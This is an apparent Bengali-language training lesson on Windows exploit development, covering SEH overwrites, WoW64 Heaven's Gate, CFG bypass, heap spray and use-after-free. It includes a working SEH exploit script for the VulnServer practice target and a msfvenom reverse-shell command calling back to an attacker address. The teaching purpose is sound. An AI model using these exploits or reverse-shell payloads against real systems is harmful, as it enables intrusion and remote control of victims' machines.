# ক্লাস ০২: Windows Exploit Development — SEH, WoW64, CFG Bypass 💥

> **লেভেল:** Elite | **পূর্বশর্ত:** Buffer overflow basics, x86/x64 Assembly, WinDbg

---

## 🎯 এই ক্লাসে যা শিখব

- Structured Exception Handling (SEH) overwrite
- WoW64 (32-bit on 64-bit) exploitation
- Control Flow Guard (CFG) bypass techniques
- Heap Spray + Use-After-Free on Windows
- Windows Exploit Mitigations bypass চেকলিস্ট

---

## 🛡️ Windows Exploit Mitigations

```
Stack Canary (GS)     → Stack উপরে canary value রাখা হয়
ASLR                  → Base address randomize
DEP/NX                → Stack/Heap non-executable
SafeSEH               → SEH chain validation
SEHOP                 → SEH Overwrite Protection
CFG                   → Indirect call targets validate
CET (Shadow Stack)    → Return address protect (modern)
```

---

## 📌 SEH Exploitation

### SEH কী?

Windows Exception Handling-এর chain — প্রতিটি frame-এ next handler pointer থাকে।

```
Stack Layout (with SEH):
┌─────────────────────┐ Higher Address
│ Exception Handler   │ ← আমরা এটা overwrite করি
│ Next SEH Record     │
│ Local Variables     │
│ ...                 │
│ Overflow Buffer     │ ← এখানে input দিই
└─────────────────────┘ Lower Address
```

### SEH Exploit

```python
#!/usr/bin/env python3
# Vulnserver GMON command SEH exploit

import socket
import struct

# 1. Crash offset খুঁজুন (pattern_create দিয়ে)
offset_to_nseh = 3518   # Next SEH Record offset
offset_to_seh  = 3522   # SEH Handler offset

# 2. "POP POP RETN" gadget খুঁজুন (SafeSEH disabled DLL তে)
# mona.py: !mona seh -n (no ASLR) -o (no OS DLL)
pop_pop_ret = struct.pack("<I", 0x625011AF)  # essfunc.dll

# 3. Shellcode (Meterpreter)
shellcode = (
    b"\xfc\xe8\x82\x00\x00\x00\x60\x89\xe5\x31\xc0\x64\x8b"
    # ... (msfvenom -p windows/shell_reverse_tcp LHOST=... -f python -b '\x00')
    b"\x90" * 50  # NOP sled placeholder
)

# 4. Payload construct করুন
nop = b"\x90" * 8
jmp_over = b"\xeb\x08\x90\x90"   # JMP over SEH (jump forward 8 bytes)

payload  = b"A" * offset_to_nseh
payload += jmp_over               # Next SEH: short jump
payload += pop_pop_ret            # SEH Handler: POP POP RETN
payload += nop
payload += shellcode
payload += b"C" * (5000 - len(payload))

# 5. Send
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("192.168.1.110", 9999))
s.recv(1024)
s.send(b"GMON /.:/" + payload)
s.close()
print("[+] Payload sent!")
```

---

## 🌉 WoW64 Exploitation

32-bit malware on 64-bit Windows — Heaven's Gate technique.

```asm
; Heaven's Gate: 32-bit process থেকে 64-bit code চালান
; WoW64 subsystem এটা allow করে

[BITS 32]
heaven_gate:
    call next
next:
    pop  eax
    add  eax, (code64 - next)
    push 0x33           ; CS = 0x33 → 64-bit code segment
    push eax
    retf                ; Far return → jumps to 64-bit mode

[BITS 64]
code64:
    ; এখন 64-bit মোডে আছি!
    ; 64-bit syscall সরাসরি করা যাবে
    xor  rax, rax
    mov  rax, 0x3C     ; sys_exit
    xor  rdi, rdi
    syscall
```

```c
// Heaven's Gate C implementation
// WoW64 process থেকে 64-bit NTAPI call করুন
typedef NTSTATUS(WINAPI* NtAllocateVirtualMemory64)(
    ULONG64 ProcessHandle,
    PULONG64 BaseAddress,
    ULONG64 ZeroBits,
    PULONG64 RegionSize,
    ULONG AllocationType,
    ULONG Protect
);

// x64 শুধু ntdll.dll থেকে function resolve করুন
ULONG64 GetNtdll64Base() {
    // PEB64 থেকে ntdll.dll base address পান
    // TEB.NtTib.Self এ x64 TEB pointer আছে
    ULONG64 teb64;
    __asm__ volatile(
        "mov %%gs:0x30, %0\n"
        : "=r"(teb64)
    );
    // PEB64 → Ldr → InMemoryOrderModuleList traverse করুন
    return 0; // simplified
}
```

---

## 🚧 CFG (Control Flow Guard) Bypass

```c
// CFG কীভাবে কাজ করে
// Indirect call এর আগে __guard_check_icall() call হয়
// Valid function pointer হলে allow, নয়তো crash

// Bypass Method 1: CFG Bitmap manipulation
// শুধু kernel access-এর মাধ্যমে possible

// Bypass Method 2: SetProcessValidCallTargets API
// Attacker-controlled call target add করুন
#include <windows.h>

void BypassCFG(PVOID targetAddr) {
    PROCESS_MITIGATION_CONTROL_FLOW_GUARD_POLICY cfgPolicy;

    // CFG check disable করুন আমাদের function pointer জন্য
    CFG_CALL_TARGET_INFO callTargets[1];
    callTargets[0].Offset = (ULONG_PTR)targetAddr;
    callTargets[0].Flags = CFG_CALL_TARGET_VALID;

    // Virtual address range identify করুন
    MEMORY_BASIC_INFORMATION mbi;
    VirtualQuery(targetAddr, &mbi, sizeof(mbi));

    // CFG bitmap আপডেট করুন
    SetProcessValidCallTargets(
        GetCurrentProcess(),
        mbi.AllocationBase,
        mbi.RegionSize,
        1, callTargets
    );

    printf("[+] CFG bypass: %p marked as valid\n", targetAddr);
}

// Bypass Method 3: Export forwarding
// Valid exports এ CFG validation নেই
// ROP gadgets ব্যবহার করুন valid exports থেকে
```

---

## 🔍 Heap Spray + UAF

```c
// Use-After-Free vulnerability example
typedef struct _NODE {
    int value;
    void (*callback)(struct _NODE*);  // function pointer
    char data[64];
} NODE;

NODE* g_freed_node = NULL;

void vuln_free(NODE* node) {
    g_freed_node = node;
    free(node);  // free করা হলো কিন্তু pointer dangling থেকে গেল
}

void use_freed() {
    if (g_freed_node) {
        // g_freed_node আমরা control করতে পারি
        g_freed_node->callback(g_freed_node);  // UAF!
    }
}

// Exploit: freed chunk reallocate করুন আমাদের data দিয়ে
// তারপর callback → shellcode
```

```python
#!/usr/bin/env python3
# Heap Spray via JavaScript (Browser context)

spray_js = """
var spray = [];
var shellcode = unescape("%u4141%u4141...");  // shellcode

// Heap spray: 200MB অঞ্চলে shellcode spread করুন
for (var i = 0; i < 0x2000; i++) {
    var chunk = unescape("%u0c0c%u0c0c");     // 0x0c0c0c0c = target addr
    while (chunk.length < 0x40000) {
        chunk = chunk + chunk;
    }
    spray.push(chunk.substring(0, 0x40000 - shellcode.length) + shellcode);
}
"""
print("[*] Heap spray payload:", len(spray_js), "bytes")
```

---

## 🛠️ Exploit Development Tools

| Tool                  | ব্যবহার                             |
| --------------------- | ----------------------------------- |
| **WinDbg + mona.py**  | Stack/heap analysis, gadget finding |
| **Immunity Debugger** | Classic exploit dev, mona.py        |
| **ROPgadget**         | ROP chain assembly                  |
| **pwntools**          | Exploit scripting                   |
| **VulnServer**        | Practice target                     |
| **EMET/WDEG**         | Mitigation testing                  |

---

## 💻 Lab: VulnServer Complete Exploit

```bash
# Environment Setup
# 1. Windows XP/7 VM (exploitme.exe)
# 2. Immunity Debugger + mona.py
# 3. Kali Linux (attacker)

# Step 1: Crash খুঁজুন
python3 -c "print('A'*5000)" | nc 192.168.1.110 9999

# Step 2: Offset খুঁজুন
msf-pattern_create -l 5000
# EIP তে pattern দেখুন, offset calculate করুন
msf-pattern_offset -q 39694438

# Step 3: Bad chars test
# Step 4: JMP ESP খুঁজুন (mona: !mona jmp -r esp)
# Step 5: Shellcode তৈরি
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.1.5 LPORT=4444 \
    -f python -b '\x00\x0a\x0d' -v shellcode

# Step 6: Exploit লিখুন ও test করুন
```

---

## ✅ চেকলিস্ট

- [ ] SEH overwrite lab সম্পন্ন (VulnServer GMON)
- [ ] safeSEH disabled DLL তে POP POP RETN খুঁজেছি
- [ ] WoW64 Heaven's Gate concept বুঝেছি
- [ ] CFG কীভাবে bypass করা যায় জানি
- [ ] UAF vulnerability lab তৈরি করেছি
- [ ] Heap spray technique বুঝেছি
- [ ] Complete exploit chain লিখেছি
